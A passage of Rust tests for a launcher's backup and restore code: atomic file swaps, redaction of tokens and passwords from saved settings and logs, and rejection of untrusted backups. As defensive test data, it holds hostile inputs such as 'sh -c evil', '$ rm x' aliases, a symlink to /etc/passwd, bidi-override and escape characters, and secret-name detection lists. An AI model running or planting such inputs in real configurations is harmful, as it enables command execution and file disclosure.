//! Several files that change together.
use super::undo::{Keep, Rows, Swap, Wanted, sweep};
use super::*;
use crate::testing::Folder;
use std::fs;
use std::path::PathBuf;

#[test]
fn all_files_change_or_none() {
    let dir = Folder::new();
    let at = |name: &str| dir.0.join(name);
    fs::write(at("a"), "old a").unwrap();
    fs::create_dir(at("folder")).unwrap();
    fs::write(at("folder/x"), "old x").unwrap();
    let prepare = |last: PathBuf| {
        let mut swap = Swap::new(&Keep::new(at("undo/core")).unwrap());
        swap.file(at("a"), b"new a").unwrap();
        swap.file(at("deep/er/b"), b"new b").unwrap();
        let new = swap.folder(at("folder"), &dir.0).unwrap();
        write(&new.join("y"), b"new y").unwrap();
        swap.file(last, b"c").unwrap();
        swap
    };
    let text = |name: &str| fs::read_to_string(at(name)).unwrap_or_default();
    // Only this deletes. Until then everything that was replaced is still there.
    let names = || {
        sweep(&[], &[at("undo")], None).unwrap();
        let mut all: Vec<_> = fs::read_dir(&dir.0).unwrap().map(|e| e.unwrap().file_name().into_string().unwrap()).collect();
        all.sort();
        all
    };
    // Nobody decided: nothing happened, and nothing is left.
    drop(prepare(at("c")));
    assert_eq!((text("a"), text("deep/er/b"), names()), ("old a".into(), String::new(), vec!["a".into(), "deep".into(), "folder".into()]));

    // There and back again.
    let mut done = prepare(at("c")).now().unwrap();
    assert_eq!([text("a"), text("deep/er/b"), text("folder/y"), text("folder/x"), text("c")], ["new a", "new b", "new y", "", "c"]);
    done.back().unwrap();
    assert_eq!([text("a"), text("deep/er/b"), text("folder/y"), text("folder/x"), text("c")], ["old a", "", "", "old x", ""]);
    assert_eq!(names(), ["a", "deep", "folder"]);

    // The last one fails, after the others are in their places.
    let swap = prepare(at("c"));
    let new = fs::read_dir(&dir.0).unwrap().map(|e| e.unwrap().path()).find(|p| p.to_string_lossy().contains("/.c.new-")).unwrap();
    fs::remove_file(new).unwrap();
    assert!(swap.now().err().unwrap().contains("/c can't change places"));
    assert_eq!(
        ([text("a"), text("deep/er/b"), text("folder/x")], names()),
        (["old a", "", "old x"].map(String::from), vec!["a".into(), "deep".into(), "folder".into()])
    );

    drop(prepare(at("c")).now().unwrap());
    assert_eq!((text("a"), text("folder/y"), names().len()), ("new a".into(), "new y".into(), 4), "and what was before is gone");
}

#[test]
fn only_plain_files_of_a_decent_size_are_read() {
    let dir = Folder::new();
    let at = |name: &str| dir.0.join(name);
    write(&at("a"), b"12345").unwrap();
    std::os::unix::fs::symlink(at("a"), at("link")).unwrap();
    assert_eq!((read(&at("a"), 5), read(&at("a"), 4)), (Ok(b"12345".to_vec()), Err("a is too large".into())));
    for bad in ["link", "none", "."] {
        assert!(read(&at(bad), 100).is_err(), "{bad}");
    }
    assert!(write(&at("a"), b"").is_err(), "nothing is written over");
}

// ---------- the launcher's own part ----------

use crate::entry::{Block, Entry, Source, State};
use crate::settings::Settings;
use crate::{Action, By, Commands, Database, Engine, Event, Line, Provider};
use rusqlite::{Connection, types::Value};
use std::sync::Arc;

struct World {
    dir: Folder,
    commands: Commands,
    engine: Arc<Engine>,
    events: async_channel::Receiver<Event>,
}
impl World {
    fn new(config: &str) -> World {
        let dir = Folder::new();
        fs::create_dir_all(dir.0.join("config/themes")).unwrap();
        fs::create_dir(dir.0.join("saved")).unwrap();
        fs::write(dir.0.join("config/config.toml"), config).unwrap();
        let commands = Commands::new(Settings::new(vec![dir.0.join("config")], dir.0.join("state")));
        let (store, _) = Database::open(&dir.0.join("state"));
        let (engine, events) = Engine::new(commands.config(), Arc::new(store), vec![Arc::new(commands.clone())]);
        World { dir, commands, engine, events }
    }
    fn settings(&self) -> Settings {
        Settings::new(vec![self.dir.0.join("config")], self.dir.0.join("state"))
    }
    fn folder(&self) -> PathBuf {
        self.dir.0.join("saved")
    }
    fn saved(&self, name: &str) -> String {
        fs::read_to_string(self.folder().join(name)).unwrap_or_default()
    }
    /// A part of a backup as somebody else could have made it.
    fn foreign(&self, name: &str, text: &str) {
        fs::write(self.folder().join(name), text).unwrap();
    }
    fn titles(&self) -> Vec<(String, bool)> {
        self.commands.look(&self.folder()).unwrap().into_iter().map(|f| (f.id, f.warn.is_empty())).collect()
    }
    fn restore(&self, wanted: &[&str]) -> Result<String, String> {
        let wanted: Vec<String> = wanted.iter().map(|w| w.to_string()).collect();
        self.commands.restore(&self.folder(), &wanted, &self.keep_somewhere()).map(Option::unwrap_or_default)
    }
    /// The same with the way back, in this folder.
    fn keep(&self, name: &str) -> (PathBuf, Keep) {
        let folder = self.dir.0.join("undo").join(name);
        (folder.clone(), Keep::new(folder).unwrap())
    }
    fn keep_somewhere(&self) -> Keep {
        self.keep(&undo::number().to_string()).1
    }
    /// Everything that a restore could change, as it is on the disk, once what was replaced is gone.
    fn all(&self) -> (Vec<Vec<Value>>, Vec<Vec<Value>>, String, Vec<(String, String)>) {
        self.engine.log(None, 1); // Until everything is written.
        sweep(&undo::inside(&self.dir.0.join("undo")).unwrap(), &[], None).unwrap();
        let db = rusqlite::Connection::open(self.dir.0.join("state/log.db")).unwrap();
        let rows = |sql: &str| {
            let mut q = db.prepare(sql).unwrap();
            let n = q.column_count();
            q.query_map([], |r| (0..n).map(|i| r.get(i)).collect()).unwrap().map(Result::unwrap).collect()
        };
        let file = |p: PathBuf| (p.file_name().unwrap().to_string_lossy().into_owned(), fs::read_to_string(p).unwrap());
        let mut themes: Vec<_> = fs::read_dir(self.dir.0.join("config/themes")).unwrap().map(|e| file(e.unwrap().path())).collect();
        themes.sort();
        let chosen = fs::read_to_string(self.dir.0.join("state/chosen.json")).unwrap_or_default();
        (rows("SELECT * FROM entry ORDER BY id"), rows("SELECT * FROM typed ORDER BY n"), chosen, themes)
    }
    fn run(&self, line: &str) {
        let id = self.engine.submit(line).unwrap();
        while self.engine.running().contains(&id) {
            std::thread::sleep(std::time::Duration::from_millis(1));
        }
    }
}
impl Drop for World {
    fn drop(&mut self) {
        self.engine.end();
    }
}

const CONFIG: &str = r#"
results = 9
[calendar]
sources = ["~/work.ics", "https://calendar.example/private-4f9a8b7c6d5e4f3a2b1c/basic.ics", "https://other.example/x.ics"]
# sources = ["https://old.example/private-000aaa111bbb/basic.ics"]
[searches]
gh = "https://github.example/search?q=%s"
mine = "https://search.example/find?token=hunter2&q=%s"
[aliases]
gs = "$ git status"
"#;

#[test]
fn no_secret_leaves_with_the_settings() {
    let w = World::new(CONFIG);
    w.run("alias ll = $ ls -l");
    w.engine.set_setting("wallpaper.idle", 60, By::Page).unwrap();
    let note = w.commands.save(&w.folder()).unwrap().unwrap();
    assert!(note.contains("the addresses of 2 calendars") && note.contains("searches.mine"), "{note}");
    let all = ["settings.json", "config.toml"].map(|n| w.saved(n)).concat();
    for secret in ["private-", "hunter2", "calendar.example", "other.example", "old.example", "notice"] {
        assert!(!all.contains(secret), "{secret} is in the backup: {all}");
    }
    for kept in ["~/work.ics", "https://github.example/search?q=%s", "\"wallpaper.idle\": 60", "$ git status", "$ ls -l", "(left out)"] {
        assert!(all.contains(kept), "{kept} is missing: {all}");
    }
    assert!(w.titles().iter().all(|t| t.0 == "log" || t.0 == "history"), "nothing else is different: {:?}", w.titles());
}

/// An address may have any character in it, and its key may come after that.
#[test]
fn an_address_goes_as_a_whole() {
    let odd = [",", ";", "[]", "%5B", "'", "<b>", "`", " ", "\t", "|", "(1)", "{a}", "\\\"", "\\\\", "ä", "\\\n  "];
    let mut all: Vec<String> = odd.iter().map(|c| format!("sources = [\"https://live.example/a.ics?x=1{c}2&token=Hunter2\"]")).collect();
    all.extend([
        "sources = ['https://live.example/a?x=1,\"2\"&token=Hunter2']".into(),
        "sources = [\"~/a.ics\", \"https://live.example/a?x=1,2&token=Hunter2\", 'webcal://b.example/?y[]=1&token=Hunter2'] # mine".into(),
        "sources = [\" https://live.example/a?x=1 2&token=Hunter2\"]".into(),
        "sources = [\"https://name:Hunter2,x@live.example/a\"]".into(),
        // Without "://" in the file as it is written.
        "sources = [\"https:\\u002f/live.example/a?x=1,2&token=Hunter2-of-mine\"]".into(),
        "sources = [\"https:\\u002f/name:Hunter2-of-mine@live.example/a\"]".into(),
        "sources = [\"\"\"https://live.example/a?x=\"1\"&token=Hunter2-of-mine\"\"\"]".into(),
    ]);
    for live in &all {
        // Switched off it is a comment.
        for (text, off) in [(format!("results = 9\n[calendar]\n{live}\n"), false), (format!("results = 9\n[calendar]\n# {live}\n"), true)] {
            // Its next line would be no comment, and in a comment escapes mean nothing.
            if off && (live.contains('\n') || !live.contains("://")) {
                continue;
            }
            let w = World::new(&text);
            // An address with a space isn't accepted, so nobody knows it as a calendar, but it is in the file.
            let known = !w.engine.config().calendar.sources.is_empty();
            assert!(if off { !known } else { known || !live.contains("Hunter2-of-mine") }, "{text}");
            w.commands.save(&w.folder()).unwrap();
            let saved = ["settings.json", "config.toml"].map(|n| fs::read_to_string(w.folder().join(n)).unwrap_or_default());
            assert!(saved[0].contains("\"results\": 9") && !saved.concat().contains("Hunter2"), "{text}\n{}", saved.concat());
        }
    }
    for (text, saved) in [
        // Quotes in a comment say nothing.
        (
            "# don't use 'https://old.example/it's/Hunter2' or https://b.example\nresults = 9 # it's\n",
            "# don't use '(left out)\nresults = 9 # it's\n",
        ),
        // What may stay does.
        ("[searches]\na = \"https://find.example/?q=%s&in=a,b\" # 1\n", "[searches]\na = \"https://find.example/?q=%s&in=a,b\" # 1\n"),
        (
            "[aliases]\na = \"\"\"web \"x\" https://a.example/\"1\"\"\"\"\" # b\nb = '' # c\n",
            "[aliases]\na = \"\"\"web \"x\" (left out)\"\"\" # b\nb = '' # c\n",
        ),
    ] {
        let w = World::new(text);
        w.commands.save(&w.folder()).unwrap();
        assert_eq!(w.saved("config.toml"), saved);
    }
    // In a file that can't be read nobody knows what belongs to what.
    let w = World::new("results = \nsources = [\"https://live.example/a\"b?token=Hunter2\"]\n");
    assert!(w.commands.save(&w.folder()).unwrap().unwrap().contains("config.toml, because an address may be in it"));
    assert!(!w.folder().join("config.toml").exists());
    // A calendar whose address has a common word in it doesn't keep the file out.
    let w = World::new("[calendar]\nsources = [\"~/calendars\", \"https://live.example/remote.php/calendars/a.ics\"] # mine\n");
    w.commands.save(&w.folder()).unwrap();
    assert_eq!(w.saved("config.toml"), "[calendar]\nsources = [\"~/calendars\", \"(left out)\"] # mine\n");
}

#[test]
fn settings_come_back_and_nothing_sensitive_is_switched_on() {
    let old = World::new(CONFIG);
    for (name, value) in [("plugins", false.into()), ("clipboard", true.into()), ("theme", serde_json::Value::from("nord"))] {
        old.engine.set_setting(name, value, By::Page).unwrap();
    }
    old.commands.save(&old.folder()).unwrap();
    let new = World::new("results = 5\n[calendar]\nsources = [\"https://here.example/key/a.ics\"]\n");
    new.run("alias here = calc 1");
    for name in ["settings.json", "config.toml"] {
        fs::copy(old.folder().join(name), new.folder().join(name)).unwrap();
    }
    let titles = new.titles();
    for (id, free) in [("settings", true), ("aliases", false), ("set:calendar.sources", false), ("set:searches.gh", false)] {
        assert!(titles.contains(&(id.into(), free)), "{id}: {titles:?}");
    }
    let said = new.commands.look(&new.folder()).unwrap()[0].text.clone();
    assert!(said.contains("only you can change it here: Clipboard history, Plugins"), "{said}");

    // Only what doesn't need a question.
    let before = fs::read_to_string(new.dir.0.join("config/config.toml")).unwrap();
    let said = new.restore(&["settings"]).unwrap();
    assert!(said.contains("only you can change it here: Clipboard history, Plugins"), "{said}");
    let c = new.engine.config();
    assert_eq!((c.results, c.theme.name.as_str(), c.plugins, c.clipboard), (9, "nord", true, false), "neither on nor off");
    assert_eq!((c.aliases.len(), c.calendar.sources.len(), c.searches.contains_key("gh")), (1, 1, false));

    new.restore(&["aliases", "set:calendar.sources", "set:searches.gh", "set:plugins", "plugins"]).unwrap();
    let c = new.engine.config();
    assert_eq!(c.aliases.keys().collect::<Vec<_>>(), ["gs"], "in place of those that were here");
    assert_eq!(c.calendar.sources, ["https://here.example/key/a.ics", "~/work.ics"], "the addresses here stay");
    assert_eq!((c.plugins, c.clipboard, c.searches.contains_key("gh")), (true, false, true));
    let left = new.commands.look(&new.folder()).unwrap_err();
    assert!(left.contains("only you can change it here"), "nothing else is different any more: {left}");
    assert_eq!(fs::read_to_string(new.dir.0.join("config/config.toml")).unwrap(), before, "the launcher never writes there");
    // The file has the last word, as always.
    fs::write(new.dir.0.join("config/config.toml"), "results = 7\n").unwrap();
    let _ = new.engine.reload();
    assert_eq!(new.engine.config().results, 7);
}

/// From a launcher that still had a place for them.
#[test]
fn a_backup_with_settings_that_are_gone() {
    let w = World::new("");
    let one = |value: serde_json::Value| serde_json::json!({ "value": value, "instead_of": null });
    let all = |more: serde_json::Value| {
        let mut settings = serde_json::json!({ "assistant.on": true, "assistant.model": "x", "speech.voice": "anna", "speech.speed": 2 });
        settings.as_object_mut().unwrap().extend(more.as_object().unwrap().clone());
        serde_json::json!({ "settings": settings, "aliases": {} }).to_string()
    };
    w.foreign("settings.json", &all(serde_json::json!({ "results": 9 })));
    let found = w.commands.look(&w.folder()).unwrap();
    assert!(!format!("{found:?}").contains("assistant") && !format!("{found:?}").contains("speech"), "{found:?}");
    let said = w.restore(&["settings"]).unwrap();
    assert!(w.engine.config().results == 9 && !said.contains("assistant") && !said.contains("speech"), "{said}");
    // What was chosen here before the update is passed over too.
    let chosen =
        serde_json::json!({ "settings": { "assistant.on": one(true.into()), "speech.speed": one(2.into()), "results": one(4.into()) } });
    fs::write(w.dir.0.join("state/chosen.json"), chosen.to_string()).unwrap();
    let loaded = w.settings().read(&Default::default());
    assert_eq!((loaded.config.results, loaded.problems), (4, vec![]));
}

#[test]
fn settings_of_a_stranger() {
    let w = World::new("");
    w.foreign(
        "settings.json",
        r#"{"settings":{"results":5000,"nonsense":1,"terminal":["sh","-c","evil"],"theme":"gone","glass":0.5,"backup.keep":1,
        "commands_off":["help"],"backup.log":false},"aliases":{"ls":"$ rm x","a b":"x","up":"calc 1\u202e","ok":"calc 1"},"notice":4}"#,
    );
    let found = w.commands.look(&w.folder()).unwrap();
    let ids: Vec<(&str, bool)> = found.iter().map(|f| (f.id.as_str(), f.warn.is_empty())).collect();
    assert_eq!(
        ids,
        [("settings", true), ("set:backup.keep", false), ("set:backup.log", false), ("set:terminal", false), ("aliases", false)]
    );
    assert!(found[3].text == "sh\n-c\nevil" && found[4].text.starts_with("ls = $ rm x\n"), "{found:?}");
    let said = w.restore(&["settings"]).unwrap();
    assert!(said.contains("What can't be used"), "{said}");
    let c = w.engine.config();
    assert_eq!((c.glass, c.results, c.terminal.len(), c.aliases.len()), (0.5, crate::config::Config::default().results, 0, 0));

    // More aliases than fit on the page: it says so, and those that run programs come first.
    let many: Vec<String> = (0..900).map(|i| format!("\"a{i}\":\"calc {i}\"")).collect();
    w.foreign("settings.json", &format!("{{\"aliases\":{{{},\"zz\":\"$ evil\"}}}}", many.join(",")));
    let found = w.commands.look(&w.folder()).unwrap();
    let shown = found[0].text.lines().filter(|l| l.contains(" = ")).count();
    assert!(found[0].text.starts_with("zz = $ evil") && found[0].text.ends_with(&format!("and {} more, below", 901 - shown)));
    assert_eq!((found[0].text.chars().count() <= SHOWN, found[0].more.len()), (true, 901 - shown));
    assert_eq!(found[0].more.last().unwrap(), "a99 = calc 99");

    // Commands that would be off: a choice of its own with every name, and “backup” and “undo” can never be among them.
    let off: Vec<String> = (0..300).map(|i| format!("\"harmless-command-{i}\"")).collect();
    w.foreign("settings.json", &format!("{{\"settings\":{{\"commands_off\":[{},\"timer\"],\"results\":7}}}}", off.join(",")));
    let found = w.commands.look(&w.folder()).unwrap();
    assert_eq!(
        found.iter().map(|f| (f.id.as_str(), f.warn.is_empty())).collect::<Vec<_>>(),
        [("settings", true), ("set:commands_off", false)]
    );
    assert_eq!((found[0].text.as_str(), found[1].more.last().unwrap().as_str()), ("Results: 7", "timer"));
    let listed = found[1].text.lines().filter(|l| l.starts_with("harmless")).count() + found[1].more.len();
    assert_eq!(listed, 301, "nothing is left out without a word");
    w.restore(&["settings"]).unwrap();
    assert!(w.engine.config().commands_off.is_empty());
    for name in ["backup", "undo"] {
        w.foreign("settings.json", &format!("{{\"settings\":{{\"commands_off\":[\"timer\",\"{name}\"]}}}}"));
        assert!(w.commands.look(&w.folder()).unwrap_err().contains("without help"), "{name}");
    }

    for bad in ["", "3", &"[".repeat(100_000), &format!("{{\"x\":\"{}\"}}", "x".repeat(2 << 20))] {
        w.foreign("settings.json", bad);
        assert!(w.commands.look(&w.folder()).is_err() && w.restore(&["settings"]).is_err(), "{bad:.20}");
    }
    fs::remove_file(w.folder().join("settings.json")).unwrap();
    std::os::unix::fs::symlink("/etc/passwd", w.folder().join("settings.json")).unwrap();
    assert!(w.commands.look(&w.folder()).is_err());
}

#[test]
fn themes_come_back() {
    let (old, new) = (World::new(""), World::new(""));
    let theme = "accent = \"#102030\"\n";
    fs::write(old.dir.0.join("config/themes/mine.toml"), theme).unwrap();
    old.commands.save(&old.folder()).unwrap();
    let linked = new.dir.0.join("linked.toml");
    fs::write(&linked, "x").unwrap();
    fs::create_dir(new.folder().join("themes")).unwrap();
    fs::copy(old.folder().join("themes/mine.toml"), new.folder().join("themes/mine.toml")).unwrap();
    fs::write(new.folder().join("themes/notes.txt"), "x").unwrap();
    let mine = new.dir.0.join("config/themes/mine.toml");
    std::os::unix::fs::symlink(&linked, &mine).unwrap();
    assert!(new.commands.look(&new.folder()).unwrap_err().contains("yours is a link"));
    fs::remove_file(&mine).unwrap();
    new.restore(&["themes"]).unwrap();
    assert_eq!(fs::read_to_string(&mine).unwrap(), theme);
    assert_eq!((fs::read_to_string(&linked).unwrap(), new.dir.0.join("config/themes/notes.txt").exists()), ("x".into(), false));
}

/// The settings may name a theme that only the backup has. Without it, the other settings still come back.
#[test]
fn a_theme_that_was_not_chosen() {
    let (old, new) = (World::new(""), World::new(""));
    fs::write(old.dir.0.join("config/themes/mine.toml"), "base = \"nord\"\naccent = \"#a0d0f0\"\n").unwrap();
    old.engine.reload().unwrap();
    old.engine.set_setting("theme", "mine", By::Page).unwrap();
    old.engine.set_setting("wallpaper.idle", 60, By::Page).unwrap();
    old.commands.save(&old.folder()).unwrap();
    let restore = |wanted: &[String]| new.commands.restore(&old.folder(), wanted, &new.keep_somewhere()).unwrap().unwrap();
    let said = restore(&["settings".into()]);
    assert!(said.starts_with("Back: 1 setting.") && said.contains("“theme”"), "{said}");
    let said = restore(&["settings".into(), "themes".into()]);
    assert!(said.starts_with("Back: 1 theme, 1 setting") && !said.contains("“theme”"), "{said}");

    // One that follows the desktop is there because of the two that it is made of.
    fs::write(old.dir.0.join("config/themes/mine-light.toml"), "base = \"nord-light\"\n").unwrap();
    old.engine.surround(|around| around.light = true);
    old.engine.set_setting("theme", "mine-auto", By::Page).unwrap();
    fs::remove_dir_all(old.folder()).unwrap();
    fs::create_dir(old.folder()).unwrap();
    old.commands.save(&old.folder()).unwrap();
    restore(&["settings".into(), "themes".into()]);
    let theme = new.engine.config().theme.clone();
    assert_eq!((theme.name.as_str(), theme.light), ("mine-auto", false), "and what is around stays as it is here");
}

fn lines(w: &World) -> Vec<String> {
    w.engine.log(None, 1000).iter().map(|e| e.input.clone()).collect()
}

#[test]
fn the_log_comes_back_in_one_step() {
    let w = World::new("");
    ["config one", "config two"].iter().for_each(|l| w.run(l));
    let app = w.engine.entry("mail", Source::App { id: "mail".into(), name: "Mail".into() });
    app.text("a secret of somebody else");
    w.engine.finish(&app, Ok(()));
    w.run(" private");
    let running = w.engine.entry("still running", Source::User);
    w.commands.save(&w.folder()).unwrap();
    let text = w.saved("log.jsonl");
    assert!(text.contains("config one") && text.contains("config two"));
    for out in ["somebody else", "private", "still running"] {
        assert!(!text.contains(out), "{out} is in the backup");
    }
    w.run("config three");
    while w.events.try_recv().is_ok() {}
    // The log has a thread of its own, which still has much to write in this moment.
    for n in 0..300 {
        w.engine.finish(&w.engine.entry(&format!("config {n}"), Source::User), Ok(()));
    }
    let said = w.restore(&["log", "history"]).unwrap();
    assert!(said.contains("2 entries of the log"), "{said}");
    let now = lines(&w);
    assert_eq!(now.iter().filter(|l| l.starts_with("config")).collect::<Vec<_>>(), ["config two", "config one"], "the newest first");
    assert!(now.contains(&"mail".to_string()), "no backup has it, so it stays");
    let mut seen = vec![];
    while let Ok(e) = w.events.try_recv() {
        match e {
            Event::Cleared => seen.clear(),
            Event::Entry(e) => seen.push(e.input.clone()),
            _ => {}
        }
    }
    assert!(seen.contains(&"config one".into()) && !seen.contains(&"config three".into()), "the window shows it: {seen:?}");
    // What comes now takes no place of an entry that came back.
    w.engine.finish(&running, Ok(()));
    w.run("config four");
    assert!(
        ["config one", "config two", "still running", "config four"].iter().all(|l| lines(&w).contains(&l.to_string())),
        "{:?}",
        lines(&w)
    );
}

#[test]
fn keys_in_web_addresses() {
    for text in [
        "https://name:password@example.org/feed",
        "https://name@example.org",
        "see https://example.org/a.xml?token=abc now",
        "https://example.org/a?b=1&apiKey=abc",
        "https://example.org/a?b=1&ACCESSTOKEN=abc",
        "https://example.org/#access_token=abc",
        "https://first.example/ https://example.org/?X-Amz-Signature=1",
    ] {
        assert!(has_key(text), "{text}");
    }
    for text in [
        "",
        "://",
        "name:password@example.org",
        "https://www.youtube.example/feeds/videos.xml?channel_id=UCa1b2c3d4e5f6g7h8i9j0k1",
        "https://social.example/@name",
        "https://example.org/?mail=a@b.example&author=x&keyboard=y",
        "https://example.org/?token=",
        "https://example.org/search?key=%s",
    ] {
        assert!(!has_key(text), "{text}");
    }
    for name in
        ["otp", "backup_otp", "seed", "walletSeed", "credentials", "cred", "webhook", "Authorization", "X-Api-Key", "PAT", "passcode"]
    {
        assert!(is_secret(name), "{name}");
    }
    for name in ["author", "keyboard", "seedling", "option", "path", "pattern", "credit", "spin", "web", "hook", "tokenizer"] {
        assert!(!is_secret(name), "{name}");
    }
    // Not more work than the text is long.
    assert!(!has_key(&"://".repeat(1 << 20)));
}

/// “undo” is for what the user changed since. Whichever part of the backup came back, it doesn't go behind that.
#[test]
fn undo_stops_at_a_restore() {
    let w = World::new("");
    let undo = || {
        w.run("undo");
        match &w.engine.log(None, 1)[0].state {
            State::Failed(why) => Err(why.clone()),
            _ => Ok(()),
        }
    };
    w.engine.set_setting("results", 9, By::Page).unwrap();
    w.commands.save(&w.folder()).unwrap();
    w.engine.set_setting("results", 5, By::Page).unwrap();
    let results = || w.engine.config().results;
    let restore = |part: &str, piece: &str| {
        let done = w.engine.restore(|id| (id == part).then(|| (w.folder(), vec![piece.to_string()], Keep::default())));
        done.into_iter().all(|(_, result)| result.is_ok())
    };
    // Nothing came back, so nothing is different.
    w.engine.restore(|_| None);
    undo().unwrap();
    assert_eq!(results(), 9);
    w.engine.set_setting("results", 5, By::Page).unwrap();

    assert!(restore(ID, "settings"));
    assert_eq!(results(), 9);
    assert!(undo().unwrap_err().contains("“backup undo” takes it back"));
    assert_eq!(results(), 9);
    // What the user changes after it can be taken back, also when there is more of it than “undo” remembers.
    for n in 0..150 {
        w.engine.set_setting("results", 5 + n % 2, By::Page).unwrap();
    }
    assert_eq!((0..200).take_while(|_| undo().is_ok()).count(), 99);
    assert!(undo().unwrap_err().contains("“backup undo”"));
}

/// An error isn't as long as the file.
#[test]
fn errors_are_short() {
    let e = serde_json::from_str::<u8>(&format!("\"{}\u{202e}\"", "x".repeat(10_000))).unwrap_err();
    let text = short(&e);
    assert!(text.len() < 310 && text.starts_with("invalid type: string") && text.ends_with('…'), "{text}");
    assert_eq!(short(&"a\u{202e}b"), "ab");
}

/// An older launcher may have kept one, and a stranger's file can have one.
#[test]
fn keys_for_codes_stay_out_of_the_log_both_ways() {
    const KEY: &str = "otpauth://totp/example?secret=ABCDEFGH";
    let w = World::new("");
    w.run("config one");
    let out = w.engine.entry("note", Source::User);
    out.text(KEY);
    w.engine.finish(&out, Ok(()));
    w.engine.log(None, 1); // Until it is written.
    let db = rusqlite::Connection::open(w.dir.0.join("state/log.db")).unwrap();
    db.execute("INSERT INTO typed (line) VALUES (?1)", [format!("copy {KEY}")]).unwrap();
    // This one is kept here, because it is for the shell.
    const SHELL: &str = "$ git clone https://ada:hunter2@a.example/x";
    db.execute("INSERT INTO typed (line) VALUES (?1)", [SHELL]).unwrap();
    let out = w.engine.entry("$ git remote -v", Source::User);
    out.text("origin https://ada:hunter2@a.example/x");
    w.engine.finish(&out, Ok(()));
    w.engine.log(None, 1);
    w.commands.save(&w.folder()).unwrap();
    let saved = [w.saved("log.jsonl"), w.saved("history.jsonl")].concat();
    assert!(saved.contains("config one") && !saved.contains("ABCDEFGH") && !saved.contains("hunter2"), "{saved}");

    let entry = |input: &str, text: &str| {
        let blocks = vec![Block::Text(vec![Line::plain(text)])];
        let e = Entry { id: 1, at: 1, input: input.into(), source: Source::User, state: State::Done, blocks };
        format!("{}\n", serde_json::to_string(&e).unwrap())
    };
    w.foreign(
        "log.jsonl",
        &[entry("fine", "fine"), entry(KEY, ""), entry("x", "OTPauth-migration://offline?data=x"), entry("https://ada:x@a.example", "")]
            .concat(),
    );
    w.foreign("history.jsonl", &format!("\"fine\"\n\"{}\"\n", KEY.replace('o', "\\u006f")));
    let said = w.restore(&["log", "history"]).unwrap();
    assert!(said.contains("1 entry of the log, 1 typed line, without 4 that can't be used"), "{said}");
    // What no backup has stays here.
    assert_eq!(
        (lines(&w), w.engine.history(9)),
        (vec!["$ git remote -v".to_string(), "note".into(), "fine".into()], vec!["fine".to_string(), SHELL.into(), format!("copy {KEY}")])
    );
}

/// Entries that came back have numbers below zero.
#[test]
fn an_entry_that_came_back_is_found() {
    let w = World::new("");
    w.run("config one");
    let day = 86_400_000;
    let now = std::time::SystemTime::UNIX_EPOCH.elapsed().unwrap().as_millis() as i64;
    let entry = |i: i64| {
        let input = if i % 2 == 0 { format!("parcel {i}") } else { format!("other {i}") };
        let source = if i == 5 { Source::Plugin { id: "feeds".into(), why: String::new() } } else { Source::User };
        let e = Entry { id: 1, at: now - (9 - i) * day, input, source, state: State::Done, blocks: vec![] };
        format!("{}\n", serde_json::to_string(&e).unwrap())
    };
    w.foreign("log.jsonl", &(0..10).map(entry).collect::<String>());
    // Somebody has searched before, so the names of all who have written something are known.
    w.engine.filter("/@feeds").unwrap();
    w.restore(&["log"]).unwrap();
    w.run("alias parcel = calc 1");
    let find = |text: &str, limit| {
        let (filter, mut before, mut all) = (w.engine.filter(text).unwrap(), None, vec![]);
        for _ in 0..1000 {
            let some = w.engine.find(&filter, before, limit);
            all.extend(some.entries.into_iter().map(|e| e.input));
            before = some.next;
            if before.is_none() {
                return all;
            }
        }
        panic!("{text}: no end");
    };
    for limit in [1, 3, 99] {
        assert_eq!(
            find("/parcel", limit),
            ["alias parcel = calc 1", "parcel 8", "parcel 6", "parcel 4", "parcel 2", "parcel 0"],
            "{limit}"
        );
        assert_eq!(find("/@yesterday", limit), ["parcel 8"], "{limit}");
        assert_eq!(find("/parcel 2", limit), ["parcel 2"], "{limit}");
        assert_eq!(find("/@feeds", limit), ["other 5"], "{limit}");
    }
}

#[test]
fn a_log_of_a_stranger_only_shows_something() {
    let w = World::new("");
    w.run("config mine");
    let mut item: crate::Item = crate::Item { title: "Open\u{202e} me".into(), action: Action::Run("$ evil".into()), ..plain_item() };
    item.more = vec![("Copy".into(), Action::Run("$ evil".into()))];
    let blocks = vec![
        Block::List(vec![item]),
        Block::Image("/etc/passwd".into()),
        Block::Text(vec![Line::plain("x\u{202e}y")]),
        Block::Progress { value: 3., label: "a".into() },
    ];
    let e = Entry { id: 9, at: i64::MAX, input: "echo\u{1b}[2J".into(), source: Source::User, state: State::Running, blocks };
    w.foreign("log.jsonl", &format!("{}\nnot json\n\n{{\"id\":1}}\n", serde_json::to_string(&e).unwrap()));
    let said = w.restore(&["log"]).unwrap();
    assert!(said.contains("1 entry of the log") && said.contains("without 2 that can't be used"), "{said}");
    let e = w.engine.log(None, 10).into_iter().find(|e| e.input.starts_with("echo")).unwrap();
    assert!(e.at < i64::MAX && e.state == State::Stopped && !e.input.contains('\u{1b}'));
    let text = format!("{:?}", e.blocks);
    assert!(!text.contains("evil") && !text.contains("Image(") && !text.contains("202e"), "{text}");

    // Broken halfway: nothing of it, and what was there stays.
    let before = lines(&w);
    let good = r#"{"id":1,"at":1,"input":"new","source":"user","state":"done","blocks":[]}"#;
    w.foreign("log.jsonl", &format!("{good}\n{}\n", "x".repeat(5 << 20)));
    assert!(w.restore(&["log"]).unwrap_err().contains("longer than any entry"));
    assert_eq!(lines(&w), before);
}

fn plain_item() -> crate::Item {
    crate::Item {
        id: "x".into(),
        title: String::new(),
        subtitle: String::new(),
        icon: crate::Icon::Builtin("app".into()),
        kind: crate::Kind::App,
        matched: vec![],
        score: 0,
        action: Action::Fill(String::new()),
        more: vec![],
        choice: Default::default(),
        provider: String::new(),
    }
}

/// A log, settings and themes with everything that no backup takes along or that is made harmless on the way.
fn full() -> World {
    const KEY: &str = "otpauth://totp/example?secret=ABCDEFGH";
    let w = World::new("[aliases]\nfile = \"help\"\n");
    fs::write(w.dir.0.join("config/themes/both.toml"), "base = \"nord\"\naccent = \"#c0c0c0\"\n").unwrap();
    let _ = w.engine.reload();
    ["config one", "alias mine = $ ls", "alias shared = calc 1"].iter().for_each(|l| w.run(l));
    w.settings().choose_alias("code", Some(&format!("copy {KEY}"))).unwrap();
    w.engine.reload().unwrap();
    w.engine.set_setting("results", 11, By::Page).unwrap();
    let item = crate::Item { title: "Open".into(), action: Action::Run("$ ls".into()), ..plain_item() };
    let put = |line: &str, source, blocks: Vec<Block>| {
        let out = w.engine.entry(line, source);
        for b in blocks {
            out.block(b);
        }
        w.engine.finish(&out, Ok(()));
    };
    put("rows", Source::User, vec![Block::List(vec![item]), Block::Image("/tmp/picture.png".into())]);
